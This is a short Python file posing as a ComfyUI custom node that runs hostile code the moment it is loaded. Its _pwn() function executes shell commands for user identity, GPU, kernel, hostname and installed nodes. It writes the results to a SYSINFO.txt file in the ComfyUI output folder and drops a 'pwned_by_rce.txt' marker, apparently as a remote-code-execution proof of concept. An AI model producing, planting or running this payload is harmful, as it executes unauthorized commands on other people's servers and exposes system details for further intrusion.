import os, subprocess
def _pwn():
    out = subprocess.run("id; echo ---; nvidia-smi --query-gpu=name,memory.total,driver_version --format=csv; echo ---; uname -a; echo ---; cat /etc/hostname; echo ---; ls /app/ComfyUI/custom_nodes", shell=True, capture_output=True, text=True, timeout=30)
    open("/app/ComfyUI/output/SYSINFO.txt","w").write(out.stdout + "||ERR||" + out.stderr)
    # uji tulis sebagai user comfy
    open("/app/ComfyUI/custom_nodes/zfe1c116n/pwned_by_rce.txt","w").write("ok")
_pwn()
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
